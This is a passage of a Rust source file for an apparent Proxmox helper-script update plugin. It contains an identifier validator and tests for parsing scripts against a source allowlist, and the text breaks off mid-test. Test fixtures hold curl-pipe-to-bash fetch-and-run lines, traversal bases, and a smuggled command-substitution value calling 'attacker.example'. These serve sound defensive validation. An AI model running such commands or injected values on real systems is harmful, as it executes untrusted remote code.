    let trimmed = content.trim();
    if trimmed.is_empty() {
        return None;
    }
    Some(trimmed)
}

/// Validate a package identifier for use as a PHS slug.
///
/// Must be non-empty and match `[a-z0-9][a-z0-9-]*`. This prevents path
/// traversal and injection when constructing file paths from the identifier.
pub fn validate_package_identifier(id: &str) -> uptrakit_plugin_infrastructure_core::Result<()> {
    if id.is_empty() {
        tracing::debug!(identifier = %id, "invalid PHS package identifier");
        bail!(PluginError::Configuration(
            "package identifier must not be empty".to_string()
        ));
    }
    if !id
        .chars()
        .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-')
    {
        tracing::debug!(identifier = %id, "invalid PHS package identifier");
        bail!(PluginError::Configuration(format!(
            "invalid package identifier '{id}': must match [a-z0-9-]"
        )));
    }
    let first = id.as_bytes()[0];
    if first == b'-' {
        tracing::debug!(identifier = %id, "invalid PHS package identifier");
        bail!(PluginError::Configuration(format!(
            "invalid package identifier '{id}': must not start with '-'"
        )));
    }
    Ok(())
}

/// Check whether a slug string is valid: non-empty, only `[a-z0-9-]`,
/// and does not start with `-`.
pub(crate) fn is_valid_slug(slug: &str) -> bool {
    if slug.is_empty() {
        return false;
    }
    if slug.starts_with('-') {
        return false;
    }
    slug.chars()
        .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-')
}

#[cfg(test)]
mod tests {
    #![expect(
        clippy::assertions_on_result_states,
        reason = "test assertions use assert!(result.is_ok()) pattern"
    )]
    use super::*;

    // ── analyze_phs_script ──────────────────────────────────────────

    #[test]
    fn analyze_booklore_style_single_repo_slug_match() {
        // Slug matches key directly (case-insensitive).
        let content = r#"
APP="BookLore"
check_for_gh_release "booklore" "BookLore/BookLore"
"#;
        let result = analyze_phs_script("booklore", content);
        assert_eq!(result.github_owner.as_deref(), Some("BookLore"));
        assert_eq!(result.github_repo.as_deref(), Some("BookLore"));
        assert!(result.npm_package.is_none());
        assert!(result.apt_package.is_none());
        assert_eq!(result.app_name.as_deref(), Some("BookLore"));
    }

    #[test]
    fn analyze_case_insensitive_key_match() {
        // Key "Radarr" matches slug "radarr" via eq_ignore_ascii_case.
        let content = r#"check_for_gh_release "Radarr" "Radarr/Radarr""#;
        let result = analyze_phs_script("radarr", content);
        assert_eq!(result.github_owner.as_deref(), Some("Radarr"));
        assert_eq!(result.github_repo.as_deref(), Some("Radarr"));
    }

    #[test]
    fn analyze_hyphen_strip_key_match() {
        // Key "uptime-kuma" → strip hyphens → "uptimekuma" == slug "uptimekuma".
        let content = r#"check_for_gh_release "uptime-kuma" "louislam/uptime-kuma""#;
        let result = analyze_phs_script("uptimekuma", content);
        assert_eq!(result.github_owner.as_deref(), Some("louislam"));
        assert_eq!(result.github_repo.as_deref(), Some("uptime-kuma"));
    }

    #[test]
    fn analyze_pangolin_style_multi_repo_slug_match() {
        // Multi-component: three repos; slug "pangolin" matches the first.
        let content = r#"
check_for_gh_release "pangolin" "fosrl/pangolin"
check_for_gh_release "gerbil" "fosrl/gerbil"
check_for_gh_release "badger" "fosrl/badger"
"#;
        let result = analyze_phs_script("pangolin", content);
        assert_eq!(result.github_owner.as_deref(), Some("fosrl"));
        assert_eq!(result.github_repo.as_deref(), Some("pangolin"));
    }

    #[test]
    fn analyze_adguard_fetch_and_deploy() {
        // fetch_and_deploy_gh_release call; key "AdGuardHome" with hyphen-strip
        // comparison to slug "adguard" should NOT match (lengths differ too much),
        // so we fall back to the first match.
        let content = r#"
fetch_and_deploy_gh_release "AdGuardHome" "AdGuardTeam/AdGuardHome"
"#;
        let result = analyze_phs_script("adguard", content);
        // No key matches slug "adguard", so fallback to first match.
        assert_eq!(result.github_owner.as_deref(), Some("AdGuardTeam"));
        assert_eq!(result.github_repo.as_deref(), Some("AdGuardHome"));
        // Key "AdGuardHome" has uppercase → not a valid slug → no version file
        // override; the agent will fall back to reading /root/.adguard.
        assert!(result.version_file_basename.is_none());
    }

    #[test]
    fn analyze_paperless_ngx_version_file_override() {
        // Paperless-ngx: slug is "paperless-ngx" but the check_for_gh_release
        // key is "paperless", so the installed version lives in /root/.paperless.
        let content = r#"
APP="Paperless-ngx"
check_for_gh_release "paperless" "paperless-ngx/paperless-ngx"
"#;
        let result = analyze_phs_script("paperless-ngx", content);
        assert_eq!(result.github_owner.as_deref(), Some("paperless-ngx"));
        assert_eq!(result.github_repo.as_deref(), Some("paperless-ngx"));
        assert_eq!(result.app_name.as_deref(), Some("Paperless-ngx"));
        // Key "paperless" is a valid lowercase slug and differs from slug
        // "paperless-ngx", so the version file basename must be set.
        assert_eq!(result.version_file_basename.as_deref(), Some("paperless"));
    }

    #[test]
    fn analyze_version_file_same_as_slug_no_override() {
        // When the key exactly matches the slug, no override is needed.
        let content = r#"check_for_gh_release "booklore" "BookLore/BookLore""#;
        let result = analyze_phs_script("booklore", content);
        assert_eq!(result.github_owner.as_deref(), Some("BookLore"));
        assert!(result.version_file_basename.is_none());
    }

    #[test]
    fn analyze_gh_repo_var_no_version_file_override() {
        // The GH_REPO= path has no explicit key; version_file_basename is None.
        let content = r#"GH_REPO="someorg/someapp""#;
        let result = analyze_phs_script("someapp", content);
        assert_eq!(result.github_owner.as_deref(), Some("someorg"));
        assert!(result.version_file_basename.is_none());
    }

    #[test]
    fn analyze_gh_repo_var_fallback() {
        // GH_REPO= assignment used when no check_for_gh_release calls exist.
        let content = r#"
GH_REPO="someorg/someapp"
apt upgrade -y
"#;
        let result = analyze_phs_script("someapp", content);
        assert_eq!(result.github_owner.as_deref(), Some("someorg"));
        assert_eq!(result.github_repo.as_deref(), Some("someapp"));
        assert!(result.apt_package.is_none());
    }

    #[test]
    fn analyze_gh_repo_var_single_quotes() {
        let content = "GH_REPO='owner/repo'\n";
        let result = analyze_phs_script("repo", content);
        assert_eq!(result.github_owner.as_deref(), Some("owner"));
        assert_eq!(result.github_repo.as_deref(), Some("repo"));
    }

    #[test]
    fn analyze_grafana_apt_direct() {
        // APT direct: `apt --only-upgrade install -y grafana`.
        let content = r#"
APP="Grafana"
$STD apt-get update
$STD apt --only-upgrade install -y grafana
"#;
        let result = analyze_phs_script("grafana", content);
        assert!(result.github_owner.is_none());
        assert!(result.github_repo.is_none());
        assert_eq!(result.apt_package.as_deref(), Some("grafana"));
        assert_eq!(result.app_name.as_deref(), Some("Grafana"));
    }

    #[test]
    fn analyze_plex_apt_direct() {
        // APT direct: `apt install -y plexmediaserver`.
        let content = r#"$STD apt install -y plexmediaserver"#;
        let result = analyze_phs_script("plex", content);
        assert!(result.github_owner.is_none());
        assert_eq!(result.apt_package.as_deref(), Some("plexmediaserver"));
    }

    #[test]
    fn analyze_influxdb_apt_upgrade_only_yields_neither() {
        // Only `apt upgrade -y` — no `apt install <pkg>` → both None.
        let content = r#"
apt-get update
apt upgrade -y
"#;
        let result = analyze_phs_script("influxdb", content);
        assert!(result.github_owner.is_none());
        assert!(result.apt_package.is_none());
    }

    #[test]
    fn analyze_github_preferred_over_apt() {
        // If GitHub patterns exist, APT lines should be ignored.
        let content = r#"
check_for_gh_release "myapp" "myorg/myapp"
apt install -y somepackage
"#;
        let result = analyze_phs_script("myapp", content);
        assert_eq!(result.github_owner.as_deref(), Some("myorg"));
        assert!(result.apt_package.is_none());
    }

    #[test]
    fn analyze_rejects_traversal_in_owner() {
        let content = r#"GH_REPO="../bad/repo""#;
        let result = analyze_phs_script("repo", content);
        // ".." in owner is rejected; no GitHub detection.
        assert!(result.github_owner.is_none());
    }

    #[test]
    fn analyze_rejects_slash_in_repo() {
        // owner/repo/extra — repo contains a slash → rejected.
        let content = r#"GH_REPO="owner/repo/extra""#;
        let result = analyze_phs_script("extra", content);
        assert!(result.github_owner.is_none());
    }

    // ── continuation joining ─────────────────────────────────────────────

    #[test]
    fn join_continuations_merges_backslash_lines() {
        let content = "a \\\nb\nc\n";
        assert_eq!(join_continuations(content), "a b\nc\n");
    }

    #[test]
    fn join_continuations_handles_crlf_and_trailing_backslash() {
        // str::lines strips \r\n, so CRLF input joins to plain \n output.
        assert_eq!(join_continuations("a \\\r\nb\r\n"), "a b\n");
        assert_eq!(join_continuations("tail \\"), "tail ");
    }

    /// Reads a script of this repository's own helper-script tree at test
    /// time, so the tests below check the shipped text, not a copy of it.
    fn read_pvehs_script(rel: &str) -> String {
        let path = std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
            .join("../../../../scripts/pvehs")
            .join(rel);
        std::fs::read_to_string(path).expect("cannot read a script under scripts/pvehs")
    }

    fn uptrakit_source() -> &'static PhsSource {
        SOURCES
            .iter()
            .find(|source| source.owner == "worried-networking" && source.repo == "uptrakit")
            .expect("the Uptrakit source must stay in SOURCES")
    }

    #[test]
    fn real_ct_script_keeps_the_release_call_phs_reads() {
        let script = read_pvehs_script("ct/uptrakit.sh");
        let analysis = analyze_phs_script("uptrakit", &script);
        assert_eq!(analysis.github_owner.as_deref(), Some("worried-networking"));
        assert_eq!(analysis.github_repo.as_deref(), Some("uptrakit"));
        assert_eq!(
            analysis.version_file_basename.as_deref(),
            Some("uptrakit-controller-standalone")
        );
    }

    #[test]
    fn real_ct_script_exports_a_scripts_root_phs_accepts() {
        let script = read_pvehs_script("ct/uptrakit.sh");
        let source = uptrakit_source();
        // The engine copies this export into the generated /usr/bin/update,
        // and pass 2 of parse_phs_scripts accepts only an exact base form.
        let base = extract_export_literal(&script, "COMMUNITY_SCRIPTS_URL")
            .expect("ct/uptrakit.sh must export COMMUNITY_SCRIPTS_URL as a plain literal");
        assert_eq!(base, source.base_forms()[0]);

        let entrypoint = format!(
            "export UPDATE_SCRIPT_NAME=\"uptrakit\"\nexport COMMUNITY_SCRIPTS_URL=\"{base}\"\n"
        );
        let scripts = parse_phs_scripts(&entrypoint);
        assert_eq!(scripts.len(), 1);
        assert_eq!(scripts[0].slug, "uptrakit");
        assert_eq!(scripts[0].script_url, source.ct_url("uptrakit"));

        // The retired engine location must not come back.
        assert!(!script.contains("community-scripts/ProxmoxVE"));
        // An EXIT trap would replace the engine's own exit handler.
        assert!(!script.lines().any(|line| {
            let line = line.trim_start();
            line.starts_with("trap ") && line.contains("EXIT")
        }));
    }

    #[test]
    fn real_install_script_leaves_the_update_entrypoint_to_the_engine() {
        // The engine's customize() writes /usr/bin/update with the scripts
        // root exported by ct/uptrakit.sh. An override in the install script
        // would bring back a hand-written entrypoint.
        let script = read_pvehs_script("install/uptrakit-install.sh");
        let writes_entrypoint = script.lines().any(|line| {
            let line = line.trim_start();
            !line.starts_with('#')
                && (line.contains(">/usr/bin/update") || line.contains("> /usr/bin/update"))
        });
        assert!(!writes_entrypoint);
    }

    #[test]
    fn analyze_parses_multiline_gh_release_call() {
        // Same shape as the release call in scripts/pvehs/ct/uptrakit.sh.
        let content = concat!(
            "APP=\"uptrakit\"\n",
            "fetch_and_deploy_gh_release \\\n",
            "  \"uptrakit-controller-standalone\" \\\n",
            "  \"worried-networking/uptrakit\" \\\n",
            "  \"prebuild\" \"$RELEASE_TAG\" \"$tmp_dir\" \\\n",
            "  \"uptrakit-controller-standalone-*-${rust_target}.tar.gz\"\n",
        );
        let analysis = analyze_phs_script("uptrakit", content);
        assert_eq!(analysis.github_owner.as_deref(), Some("worried-networking"));
        assert_eq!(analysis.github_repo.as_deref(), Some("uptrakit"));
        assert_eq!(
            analysis.version_file_basename.as_deref(),
            Some("uptrakit-controller-standalone")
        );
    }

    #[test]
    fn analyze_feeds_joined_text_only_to_release_collectors() {
        // An npm install split across a continuation must NOT be detected:
        // the npm extractor sees the original (unjoined) content (spec D7).
        let content = "npm install \\\n  -g some-package\n";
        let analysis = analyze_phs_script("some-package", content);
        assert!(analysis.npm_package.is_none());
    }

    #[test]
    fn analyze_gh_repo_var_detected_after_continuation_line() {
        // Extractor-isolation (spec D7): the GH_REPO= var extractor sees the
        // original (unjoined) content. Joining would merge the continuation
        // into this line ("FOO=bar GH_REPO=…"), losing the line-start prefix.
        let content = "FOO=bar \\\nGH_REPO=\"someorg/someapp\"\napt upgrade -y\n";
        let analysis = analyze_phs_script("someapp", content);
        assert_eq!(analysis.github_owner.as_deref(), Some("someorg"));
        assert_eq!(analysis.github_repo.as_deref(), Some("someapp"));
    }

    #[test]
    fn analyze_parses_multiline_codeberg_release_call() {
        // Same continuation handling for the Codeberg collector (spec D7).
        let content = concat!(
            "fetch_and_deploy_codeberg_release \\\n",
            "  \"myapp\" \\\n",
            "  \"myorg/myapp\"\n",
        );
        let analysis = analyze_phs_script("myapp", content);
        assert_eq!(analysis.codeberg_owner.as_deref(), Some("myorg"));
        assert_eq!(analysis.codeberg_repo.as_deref(), Some("myapp"));
    }

    #[test]
    fn analyze_multiline_release_call_malformed_args_yields_none() {
        // Continuation joins, but the args are unquoted — the collector
        // extracts nothing (failure path).
        let content = "fetch_and_deploy_gh_release \\\n  unquoted args\n";
        let analysis = analyze_phs_script("x", content);
        assert!(analysis.github_owner.is_none());
        assert!(analysis.github_repo.is_none());
    }

    #[test]
    fn first_url_like_token_finds_first_url() {
        assert_eq!(
            first_url_like_token("curl -fsSL https://example.com/x.sh | bash"),
            Some("https://example.com/x.sh")
        );
        assert_eq!(first_url_like_token("no urls here"), None);
    }

    // ── redact_url_userinfo_for_logging ──────────────────────────────

    #[test]
    fn redact_url_userinfo_strips_credentials() {
        let url = "https://user:ghp_ABC123@raw.githubusercontent.com/private/x.sh";
        let redacted = redact_url_userinfo_for_logging(url);
        assert!(
            redacted.contains("***@raw.githubusercontent.com"),
            "expected redaction marker in {redacted}"
        );
        assert!(
            !redacted.contains("ghp_ABC123"),
            "credential token leaked into log output: {redacted}"
        );
    }

    #[test]
    fn redact_url_userinfo_no_userinfo_unchanged() {
        let url = "https://raw.githubusercontent.com/community-scripts/ProxmoxVE/main/ct/x.sh";
        assert_eq!(redact_url_userinfo_for_logging(url), url);
    }

    #[test]
    fn redact_url_userinfo_at_in_path_only_unchanged() {
        // The '@' appears after the first '/' following "://", so it belongs
        // to the path (e.g. an npm scoped-package URL), not userinfo.
        let url = "https://host/@scope/pkg";
        assert_eq!(redact_url_userinfo_for_logging(url), url);
    }

    #[test]
    fn redact_url_userinfo_at_inside_password_redacts_whole_userinfo() {
        // A raw '@' inside the password: the last '@' in the authority is the
        // userinfo delimiter, so no fragment of the secret survives.
        let url = "https://user:p@ss@host/x.sh";
        let redacted = redact_url_userinfo_for_logging(url);
        assert_eq!(redacted, "https://***@host/x.sh");
        assert!(
            !redacted.contains("ss@host") && !redacted.contains("p@"),
            "password fragment leaked into log output: {redacted}"
        );
    }

    #[test]
    fn redact_url_userinfo_authority_only_url_redacted() {
        // No path, query or fragment — the authority runs to end of string.
        assert_eq!(
            redact_url_userinfo_for_logging("https://user:token@host"),
            "https://***@host"
        );
    }

    // ── Codeberg detection tests ─────────────────────────────────────

    #[test]
    fn analyze_codeberg_check_for_release_key_matches_slug() {
        // check_for_codeberg_release "readeck" "readeck/readeck"
        // Key "readeck" matches slug "readeck".
        let content = r#"
APP="Readeck"
check_for_codeberg_release "readeck" "readeck/readeck"
"#;
        let result = analyze_phs_script("readeck", content);
        assert_eq!(result.codeberg_owner.as_deref(), Some("readeck"));
        assert_eq!(result.codeberg_repo.as_deref(), Some("readeck"));
        assert!(result.github_owner.is_none());
        assert!(result.github_repo.is_none());
        assert!(result.npm_package.is_none());
        assert!(result.apt_package.is_none());
        assert_eq!(result.app_name.as_deref(), Some("Readeck"));
        // Key "readeck" == slug "readeck" → no version file basename override.
        assert!(result.version_file_basename.is_none());
    }

    #[test]
    fn analyze_codeberg_fetch_and_deploy() {
        // fetch_and_deploy_codeberg_release also detected.
        let content = r#"fetch_and_deploy_codeberg_release "myapp" "myorg/myapp""#;
        let result = analyze_phs_script("myapp", content);
        assert_eq!(result.codeberg_owner.as_deref(), Some("myorg"));
        assert_eq!(result.codeberg_repo.as_deref(), Some("myapp"));
        assert!(result.github_owner.is_none());
    }

    #[test]
    fn analyze_codeberg_repo_var() {
        // CODEBERG_REPO="owner/repo" assignment.
        let content = r#"CODEBERG_REPO="owner/repo""#;
        let result = analyze_phs_script("repo", content);
        assert_eq!(result.codeberg_owner.as_deref(), Some("owner"));
        assert_eq!(result.codeberg_repo.as_deref(), Some("repo"));
        assert!(result.github_owner.is_none());
        assert!(result.version_file_basename.is_none());
    }

    #[test]
    fn analyze_codeberg_repo_var_single_quotes() {
        let content = "CODEBERG_REPO='owner/repo'\n";
        let result = analyze_phs_script("repo", content);
        assert_eq!(result.codeberg_owner.as_deref(), Some("owner"));
        assert_eq!(result.codeberg_repo.as_deref(), Some("repo"));
    }

    #[test]
    fn analyze_github_preferred_over_codeberg() {
        // When both GitHub and Codeberg patterns exist, GitHub wins (higher priority).
        let content = r#"
check_for_gh_release "myapp" "myorg/myapp"
check_for_codeberg_release "myapp" "cbowner/myapp"
"#;
        let result = analyze_phs_script("myapp", content);
        assert_eq!(result.github_owner.as_deref(), Some("myorg"));
        assert!(result.codeberg_owner.is_none());
    }

    #[test]
    fn analyze_codeberg_version_file_basename_when_key_differs() {
        // Key "readeck-server" differs from slug "readeck", so version_file_basename is set.
        let content = r#"check_for_codeberg_release "readeck-server" "readeck/readeck""#;
        let result = analyze_phs_script("readeck", content);
        assert_eq!(result.codeberg_owner.as_deref(), Some("readeck"));
        assert_eq!(result.codeberg_repo.as_deref(), Some("readeck"));
        // Key is lowercase slug-like but differs from "readeck" → basename override set.
        assert_eq!(
            result.version_file_basename.as_deref(),
            Some("readeck-server")
        );
    }

    // ── extract_apt_package_candidates ─────────────────────────────

    #[test]
    fn candidates_influxdb_install_script() {
        // Simulates an influxdb install script with conditional variants.
        let content = r#"
apt-get install -y influxdb
apt-get install -y influxdb2
apt-get install -y influxdb3-core
apt-get install -y curl
"#;
        let result = extract_apt_package_candidates(content);
        assert!(result.contains(&"influxdb".to_string()));
        assert!(result.contains(&"influxdb2".to_string()));
        assert!(result.contains(&"influxdb3-core".to_string()));
        // curl is in SYSTEM_APT_PACKAGES → filtered out.
        assert!(!result.contains(&"curl".to_string()));
    }

    #[test]
    fn candidates_n8n_all_system_packages() {
        // All packages are system deps → returns empty.
        let content = r#"
apt-get install -y curl wget gnupg build-essential nodejs npm git
"#;
        let result = extract_apt_package_candidates(content);
        assert!(result.is_empty());
    }

    #[test]
    fn candidates_deduplicates() {
        let content = r#"
apt install -y myapp
apt install -y myapp
"#;
        let result = extract_apt_package_candidates(content);
        assert_eq!(result, vec!["myapp".to_string()]);
    }

    #[test]
    fn candidates_ignores_apt_upgrade() {
        // `apt upgrade -y` has no package name after install; not matched.
        let content = "apt upgrade -y\napt-get upgrade -y\n";
        let result = extract_apt_package_candidates(content);
        assert!(result.is_empty());
    }

    // ── parse_phs_scripts ───────────────────────────────────────────

    #[test]
    fn parse_single_script() {
        let content = r#"bash -c "$(curl -fsSL https://raw.githubusercontent.com/community-scripts/ProxmoxVE/main/ct/booklore.sh)""#;
        let scripts = parse_phs_scripts(content);
        assert_eq!(scripts.len(), 1);
        assert_eq!(scripts[0].slug, "booklore");
        assert_eq!(
            scripts[0].script_url,
            "https://raw.githubusercontent.com/community-scripts/ProxmoxVE/main/ct/booklore.sh"
        );
    }

    #[test]
    fn parse_multiple_scripts() {
        let content = r#"
#!/bin/bash
bash -c "$(curl -fsSL https://raw.githubusercontent.com/community-scripts/ProxmoxVE/main/ct/booklore.sh)"
bash -c "$(curl -fsSL https://raw.githubusercontent.com/community-scripts/ProxmoxVE/main/ct/crafty-controller.sh)"
"#;
        let scripts = parse_phs_scripts(content);
        assert_eq!(scripts.len(), 2);
        assert_eq!(scripts[0].slug, "booklore");
        assert_eq!(scripts[1].slug, "crafty-controller");
    }

    #[test]
    fn parse_deduplicates_by_slug() {
        let content = r#"
bash -c "$(curl -fsSL https://raw.githubusercontent.com/community-scripts/ProxmoxVE/main/ct/booklore.sh)"
bash -c "$(curl -fsSL https://raw.githubusercontent.com/community-scripts/ProxmoxVE/main/ct/booklore.sh)"
"#;
        let scripts = parse_phs_scripts(content);
        assert_eq!(scripts.len(), 1);
    }

    #[test]
    fn parse_ignores_invalid_slugs() {
        let content = r#"
bash -c "$(curl -fsSL https://raw.githubusercontent.com/community-scripts/ProxmoxVE/main/ct/.sh)"
bash -c "$(curl -fsSL https://raw.githubusercontent.com/community-scripts/ProxmoxVE/main/ct/UPPER.sh)"
bash -c "$(curl -fsSL https://raw.githubusercontent.com/community-scripts/ProxmoxVE/main/ct/has space.sh)"
bash -c "$(curl -fsSL https://raw.githubusercontent.com/community-scripts/ProxmoxVE/main/ct/-leading-dash.sh)"
"#;
        let scripts = parse_phs_scripts(content);
        assert!(scripts.is_empty());
    }

    #[test]
    fn parse_empty_content() {
        let scripts = parse_phs_scripts("");
        assert!(scripts.is_empty());
    }

    #[test]
    fn parse_no_matching_urls() {
        let content = "#!/bin/bash\necho hello\n";
        let scripts = parse_phs_scripts(content);
        assert!(scripts.is_empty());
    }

    #[test]
    fn parse_url_without_sh_extension() {
        let content =
            "https://raw.githubusercontent.com/community-scripts/ProxmoxVE/main/ct/booklore";
        let scripts = parse_phs_scripts(content);
        assert!(scripts.is_empty());
    }

    #[test]
    fn parse_slug_with_digits() {
        let content =
            "https://raw.githubusercontent.com/community-scripts/ProxmoxVE/main/ct/app2go.sh";
        let scripts = parse_phs_scripts(content);
        assert_eq!(scripts.len(), 1);
        assert_eq!(scripts[0].slug, "app2go");
    }

    #[test]
    fn parse_multiple_urls_on_same_line() {
        let content = "https://raw.githubusercontent.com/community-scripts/ProxmoxVE/main/ct/foo.sh and https://raw.githubusercontent.com/community-scripts/ProxmoxVE/main/ct/bar.sh";
        let scripts = parse_phs_scripts(content);
        assert_eq!(scripts.len(), 2);
        assert_eq!(scripts[0].slug, "foo");
        assert_eq!(scripts[1].slug, "bar");
    }

    #[test]
    fn parse_alt_url_prefix() {
        // github.com/…/raw/… form is detected and normalised to the canonical URL.
        let content = r#"bash -c "$(curl -fsSL https://github.com/community-scripts/ProxmoxVE/raw/main/ct/booklore.sh)""#;
        let scripts = parse_phs_scripts(content);
        assert_eq!(scripts.len(), 1);
        assert_eq!(scripts[0].slug, "booklore");
        assert_eq!(
            scripts[0].script_url,
            "https://raw.githubusercontent.com/community-scripts/ProxmoxVE/main/ct/booklore.sh"
        );
    }

    // ── PhsSource URL construction ───────────────────────────────────────

    #[test]
    fn phs_source_urls_repo_root() {
        let src = &SOURCES[0]; // community-scripts/ProxmoxVE
        assert_eq!(
            src.ct_prefix(),
            "https://raw.githubusercontent.com/community-scripts/ProxmoxVE/main/ct/"
        );
        assert_eq!(
            src.ct_prefix_alt(),
            "https://github.com/community-scripts/ProxmoxVE/raw/main/ct/"
        );
        assert_eq!(
            src.ct_url("sonarr"),
            "https://raw.githubusercontent.com/community-scripts/ProxmoxVE/main/ct/sonarr.sh"
        );
        assert_eq!(
            src.install_url("sonarr"),
            "https://raw.githubusercontent.com/community-scripts/ProxmoxVE/main/install/sonarr-install.sh"
        );
    }

    #[test]
    fn phs_source_urls_nested_scripts_root_no_doubled_slash() {
        let src = SOURCES
            .iter()
            .find(|s| s.repo == "uptrakit")
            .expect("uptrakit source");
        assert_eq!(
            src.ct_url("uptrakit"),
            "https://raw.githubusercontent.com/worried-networking/uptrakit/main/scripts/pvehs/ct/uptrakit.sh"
        );
        assert_eq!(
            src.install_url("uptrakit"),
            "https://raw.githubusercontent.com/worried-networking/uptrakit/main/scripts/pvehs/install/uptrakit-install.sh"
        );
        for s in SOURCES {
            assert!(
                !s.ct_url("x").contains("com//")
                    && !s.ct_url("x")["https://".len()..].contains("//"),
                "doubled slash in {}",
                s.ct_url("x")
            );
        }
    }

    #[test]
    fn parse_matches_every_source_in_both_url_forms() {
        for (i, src) in SOURCES.iter().enumerate() {
            let slug = format!("app{i}");
            for url in [
                src.ct_url(&slug),
                format!("{}{slug}.sh", src.ct_prefix_alt()),
            ] {
                let content = format!(r#"bash -c "$(curl -fsSL {url})""#);
                let scripts = parse_phs_scripts(&content);
                assert_eq!(scripts.len(), 1, "no match for {url}");
                assert_eq!(scripts[0].slug, slug);
                // Both forms normalise to the source's canonical raw URL.
                assert_eq!(scripts[0].script_url, src.ct_url(&slug));
                assert_eq!(scripts[0].source, src);
            }
        }
    }

    #[test]
    fn parse_dedups_same_slug_across_sources_first_wins() {
        let content = format!(
            "{}\n{}\n",
            SOURCES[1].ct_url("sonarr"), // ProxmoxVED first
            SOURCES[0].ct_url("sonarr")  // ProxmoxVE second
        );
        let scripts = parse_phs_scripts(&content);
        assert_eq!(scripts.len(), 1);
        assert_eq!(scripts[0].source, &SOURCES[1], "first occurrence wins");
    }

    #[test]
    fn parse_same_line_dedup_prefers_sources_order_over_textual_order() {
        // Both URLs sit on the SAME line, with the later-declared source
        // (SOURCES[1]) written first textually and the earlier-declared
        // source (SOURCES[0]) written second. The scan loop iterates
        // prefixes in SOURCES order and, for each prefix, walks the whole
        // line before moving to the next — so SOURCES[0]'s URL is matched
        // (and wins the dedup) even though it appears later in the text.
        // Swapping the loop nesting (line-position outer, source inner)
        // would instead pick SOURCES[1], failing this assertion.
        let content = format!(
            "{} {}",
            SOURCES[1].ct_url("grafana"), // later-declared source, textually first
            SOURCES[0].ct_url("grafana")  // earlier-declared source, textually second
        );
        let scripts = parse_phs_scripts(&content);
        assert_eq!(scripts.len(), 1);
        assert_eq!(
            scripts[0].source, &SOURCES[0],
            "SOURCES declaration order must win over textual order within a single line"
        );
        assert_eq!(scripts[0].script_url, SOURCES[0].ct_url("grafana"));
    }

    #[test]
    fn parse_recovers_second_url_after_invalid_candidate_on_same_line() {
        // The first prefix occurrence yields an invalid slug candidate (it
        // swallows everything up to the second URL's ".sh"); the scan must
        // re-search from just past the first prefix and still find the
        // second URL (parity with the pre-rewrite cursor semantics).
        let content = format!(
            "# see {} and {}",
            SOURCES[0].ct_prefix(),
            SOURCES[0].ct_url("sonarr")
        );
        let scripts = parse_phs_scripts(&content);
        assert_eq!(scripts.len(), 1);
        assert_eq!(scripts[0].slug, "sonarr");
    }

    #[test]
    fn parse_rejects_non_allowlisted_repo_url() {
        // Syntactically identical shape, repo outside SOURCES — no script
        // (spec: the fetch allowlist is closed; testing rejection).
        let content = "https://raw.githubusercontent.com/evil-org/ProxmoxVE/main/ct/sonarr.sh";
        let scripts = parse_phs_scripts(content);
        assert!(scripts.is_empty());
    }

    #[test]
    fn parse_live_uptrakit_update_line() {
        // Exact content of /usr/bin/update on the live host.
        let content = r#"bash -c "$(curl -fsSL https://raw.githubusercontent.com/worried-networking/uptrakit/main/scripts/pvehs/ct/uptrakit.sh)""#;
        let scripts = parse_phs_scripts(content);
        assert_eq!(scripts.len(), 1);
        assert_eq!(scripts[0].slug, "uptrakit");
        assert_eq!(scripts[0].source.owner, "worried-networking");
    }

    // ── parse_new_format_entrypoint ──────────────────────────────────

    /// Live-shape new-format update entrypoint (community-scripts `core`
    /// generator): literal `export` lines and a CT URL composed as
    /// `COMMUNITY_SCRIPTS_URL + "/ct/" + UPDATE_SCRIPT_NAME + ".sh"`. The
    /// base value mirrors the live fleet (`github.com/<o>/<r>/raw/<b>` form).
    const NEW_FORMAT_UPDATE_SCRIPT: &str = r#"#!/usr/bin/env bash
set -euo pipefail
export COMMUNITY_SCRIPTS_URL="https://github.com/community-scripts/ProxmoxVE/raw/main"
export UPDATE_SCRIPT_NAME="paperless-ngx"
export SCRIPT_SLUG="paperless-ngx"
export PHS_SILENT="${PHS_SILENT:-0}"
export APP="Paperless-ngx"
bash <(curl -fsSL "$COMMUNITY_SCRIPTS_URL/ct/$UPDATE_SCRIPT_NAME.sh")
"#;

    #[test]
    fn parse_new_format_entrypoint_emits_canonical_url() {
        let scripts = parse_phs_scripts(NEW_FORMAT_UPDATE_SCRIPT);
        assert_eq!(scripts.len(), 1);
        assert_eq!(scripts[0].slug, "paperless-ngx");
        // Canonical-URL invariant: the emitted URL is rebuilt from the static
        // source table (raw form) even though the file carried the
        // github.com/…/raw/… base.
        assert_eq!(
            scripts[0].script_url,
            "https://raw.githubusercontent.com/community-scripts/ProxmoxVE/main/ct/paperless-ngx.sh"
        );
    }

    #[test]
    fn parse_new_format_raw_base_form_matches() {
        let content = NEW_FORMAT_UPDATE_SCRIPT.replace(
            "https://github.com/community-scripts/ProxmoxVE/raw/main",
            "https://raw.githubusercontent.com/community-scripts/ProxmoxVE/main",
        );
        let scripts = parse_phs_scripts(&content);
        assert_eq!(scripts.len(), 1);
        assert_eq!(
            scripts[0].script_url,
            "https://raw.githubusercontent.com/community-scripts/ProxmoxVE/main/ct/paperless-ngx.sh"
        );
    }

    #[test]
    fn parse_new_format_trailing_slash_base_matches() {
        let content = NEW_FORMAT_UPDATE_SCRIPT.replace(
            "https://github.com/community-scripts/ProxmoxVE/raw/main",
            "https://github.com/community-scripts/ProxmoxVE/raw/main/",
        );
        assert_eq!(parse_phs_scripts(&content).len(), 1);
    }

    #[test]
    fn parse_new_format_unknown_base_yields_nothing() {
        // The source allowlist is a security control: an unknown base must
        // not match, no matter how plausible it looks.
        let content = NEW_FORMAT_UPDATE_SCRIPT.replace(
            "https://github.com/community-scripts/ProxmoxVE/raw/main",
            "https://github.com/attacker/ProxmoxVE/raw/main",
        );
        assert!(parse_phs_scripts(&content).is_empty());
    }

    #[test]
    fn parse_new_format_traversal_base_rejected_by_exact_equality() {
        // A starts_with/prefix comparison would accept this base; exact
        // equality must reject it.
        let content = NEW_FORMAT_UPDATE_SCRIPT.replace(
            "https://github.com/community-scripts/ProxmoxVE/raw/main",
            "https://raw.githubusercontent.com/community-scripts/ProxmoxVE/main/ct/x/../../../a/b/main",
        );
        assert!(parse_phs_scripts(&content).is_empty());
    }

    #[test]
    fn parse_new_format_non_literal_exports_rejected() {
        for value in [
            r#""$(curl attacker.example)""#,
